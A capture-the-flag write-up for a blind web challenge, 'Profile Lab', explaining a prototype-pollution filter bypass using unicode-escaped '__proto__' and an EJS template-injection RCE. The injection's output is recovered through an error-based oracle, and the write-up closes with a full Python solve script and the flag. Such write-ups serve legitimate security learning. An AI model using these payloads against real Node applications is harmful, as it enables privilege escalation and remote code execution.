## Profile Lab  

<img src="images/chall.png" width=600>

This is a blind web chall involving a webpage that allows us to create accounts and change our profile settings.  

<img src="images/webpage.png" width=600>

The only thing we are given is this source file, which just contains a few utility functions that the backend uses.  

```js
"use strict";

const ejs = require("ejs");

/*
 * Profile Lab
 * Shared server excerpts
 *
 * Account creation, preference updates, the preview worker launch,
 * preview responses, and error-handling paths are omitted.
 */

function profileApiKeyFromRequest(req) {
  const authorization = req.get("authorization") || "";
  const match = /^Bearer\s+([^\s]+)$/i.exec(authorization);
  return match ? match[1] : undefined;
}

app.post("/api/profile-api-key", requireLogin, (req, res) => {
  const apiKey = issueProfileApiKey(currentUser(req));
  res.json({ apiKey });
});

app.get("/api/profile-sync", (req, res) => {
  const user = accountForProfileApiKey(profileApiKeyFromRequest(req));
  if (!user) {
    return res.status(401).json({ error: "A valid profile API key is required." });
  }

  res.json({
    username: user.username,
    profile: {
      theme: user.profile.theme,
      language: user.profile.language,
    },
    revision: profileSyncRevision(user),
  });
});

function canPreviewCampaign(user) {
  const revision = profileSyncRevision(user);

  return typeof revision === "string" && user.isAdmin === revision;
}

function renderSignatureForPreview(signature, recipientName) {
  const locals = {
    recipient: {
      name: recipientName,
      email: `${recipientName}@example.test`,
    },
    campaign: { name: "Profile Lab 소식" },
  };

  return ejs.render(signature, locals);
}
```

There is an endpoint for previewing campaigns which requires admin privileges to access. We can thus assume that reaching `/admin` is integral to the solve.  

<img src="images/admin.png" width=600>

We will also notice that the provided source contains a `canPreviewCampaign()` utility function which grants access to `/admin`, provided that `.isAdmin` of the user account is set to the account's revision.  

This heavily implies that we need to leverage a prototype pollution vulnerability somewhere to override `.isAdmin`.  

```js
function canPreviewCampaign(user) {
  const revision = profileSyncRevision(user);

  return typeof revision === "string" && user.isAdmin === revision;
}
```

The webpage also has a `/settings` endpoint that allows us to customise the webpage's design.  

<img src="images/customise.png" width=600>

`/settings` also has a functionality for generating a new API key, which can be used to access `/api/profile-sync` for our account's revision.  

<img src="images/apikey.png" width=600>

However, more importantly, if we inspect the frontend of `/settings`, we will notice that the `/api/settings` endpoint used for modifying account settings accepts JSON input. This allows for nested properties, which further increases the likelihood of an intended prototype pollution vulnerability.  

```js
document.getElementById("save-settings").addEventListener("click", async () => {
  const status = document.getElementById("status");
  const saveButton = document.getElementById("save-settings");
  status.className = "form-status";
  status.textContent = "저장 중...";
  saveButton.disabled = true;
  try {
    const response = await fetch("/api/settings", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        theme: selectedTheme,
        emailSignature: document.getElementById("email-signature").value
      })
    });
    const result = await response.json();
    if (!response.ok) {
      throw new Error(result.error || "설정을 저장하지 못했습니다.");
    }
    status.classList.add("success");
    status.textContent = "저장했습니다.";
  } catch (error) {
    status.classList.add("error");
    status.textContent = error.message;
  } finally {
    saveButton.disabled = false;
  }
});
```

If we try sneaking a `__proto__` key into the JSON body, we get an error message that flags our input for having banned keywords, which basically confirms the prototype pollution path.  

```python
res = s.post(f'{url}/api/settings', json={
    "theme": "light",
    "emailSignature": "a",
    "__proto__": {
        "isAdmin": "<revision>"
    } 
})  # {"error":"허용되지 않는 설정 항목입니다."}
```

To bypass this, we can just send our input as a raw JSON string and unicode-escape `__proto__`.  

```python
payload = '''{
    "theme": "light",
    "emailSignature": "hacked",
    "__\\u0070\\u0072\\u006F\\u0074\\u006F__": {
        "isAdmin": "%s"
    } 
}''' % revision

res = s.post(f'{url}/api/settings', headers={'Content-Type': 'application/json'}, data=payload)
```

This allows us to finally access `/admin`.  

<img src="images/campaignpreview.png" width=600>

However, we still have to obtain the flag. The provided source file and the `/admin` frontend do not reference the flag at all, which hints that we have to get RCE somehow to read it.  

Even though EJS RCE might seem the most probable since the source file imports `ejs`, submitting the payload below doesn't affect the frontend rendering at all, which means that the server is using a patched EJS version.    

```python
payload = '''{
    "theme": "light",
    "emailSignature": "hacked",
    "__\\u0070\\u0072\\u006F\\u0074\\u006F__": {
        "isAdmin": "%s",
        "settings": {
            "view options": {
                "client": 1,
                "escapeFunction": "1; return `1337`"
            }
        }
    } 
}''' % revision

res = s.post(f'{url}/api/settings', headers={'Content-Type': 'application/json'}, data=payload)
```

If we analyse `renderSignatureForPreview()`, we will notice that `ejs.render()` is called on `signature`, which comes from the customisation functionality in `/settings` from earlier.  

```js
function renderSignatureForPreview(signature, recipientName) {
  const locals = {
    recipient: {
      name: recipientName,
      email: `${recipientName}@example.test`,
    },
    campaign: { name: "Profile Lab 소식" },
  };

  return ejs.render(signature, locals);
}
```

Passing a SSTI payload to `/api/settings` through `emailSignature` gives us an error message that flags the angle braces, which confirms that we are meant to exploit SSTI in the email signature.  

```python
res = s.post(f'{url}/api/settings', json={
    "theme": "light",
    "emailSignature": "<%- 7 * 7 %>"
})  # {"error":"설정 값에 허용되지 않는 표현이 포함되어 있습니다."}
```

We can use the unicode-escape technique from earlier to bypass the server's filter, but we still have another issue.  

The preview rendering functionality doesn't seem to reflect the execution result of our `emailSignature` payload, meaning that we don't have a way of viewing our RCE output.  

<img src="images/preview.png" width=600>

To overcome this, we can simply turn `renderSignatureForPreview()` into an error-based oracle to bruteforce our RCE output.  

```js
process.mainModule.require('child_process').execSync('<cmd>').toString().slice(<idx>, <idx + 1>) == '<char>' ? 1 : (()=>{{throw Error()}})()
```

With this, we can use our SSTI sink to execute `cat /flag`, then use our oracle to recover the RCE output, allowing us to finally retrieve the flag.  

Below is my full solve script for this challenge.  

```python
import requests
import json
import string

url = 'http://host3.dreamhack.games:19176'
s = requests.Session()

# login
creds = {
    'username': 'hacked123',
    'password': 'hacked123'
}

res = s.post(f'{url}/api/register', json=creds)
res = s.post(f'{url}/api/login', json=creds)

assert res.status_code == 200
print("> Logged in")

# get revision
res = s.post(f"{url}/api/profile-api-key")

api_key = res.json()['apiKey']
print("> API key:", api_key)

res = s.get(f'{url}/api/profile-sync', headers={
    'Authorization': f'Bearer {api_key}'
})

revision = res.json()['revision']
print("> Revision:", revision)

# rce oracle
banned = ['<', '>', 'proto', 'process', 'exec', 'flag']

def build_payload(payload):
    raw = json.dumps(payload)

    for bad in banned:  
        raw = raw.replace(bad, ''.join(f'\\u{ord(c):04x}' for c in bad))

    return raw

def rce(cmd):
    charset = string.printable
    marker = '<END>'
    output = ''

    while not output.endswith(marker):
        for char in charset:
            print("Trying:", char, '|', output)
            js = f"(process.mainModule.require('child_process').execSync('{cmd}').toString() + '{marker}').slice({len(output)}, {len(output) + 1}) == '{char}' ? 1 : (()=>{{throw Error()}})()"

            payload = {
                "theme": "light",
                "emailSignature": f"<%- {js} %>",
                "__proto__": {
                    "isAdmin": revision
                } 
            }

            res = s.post(f'{url}/api/settings', headers={'Content-Type': 'application/json'}, data=build_payload(payload))
            assert res.status_code == 200

            res = s.post(f'{url}/api/admin/preview', json={
                'subject': 'hacked',
                'message': 'hacked'
            })

            if "error" not in res.text:
                output += char
                break

    print("> Output:", output.replace(marker, ''))

rce('cat /flag')
```

Flag: `SEG{r3v1s10n_1s_n0t_4_r0l3}`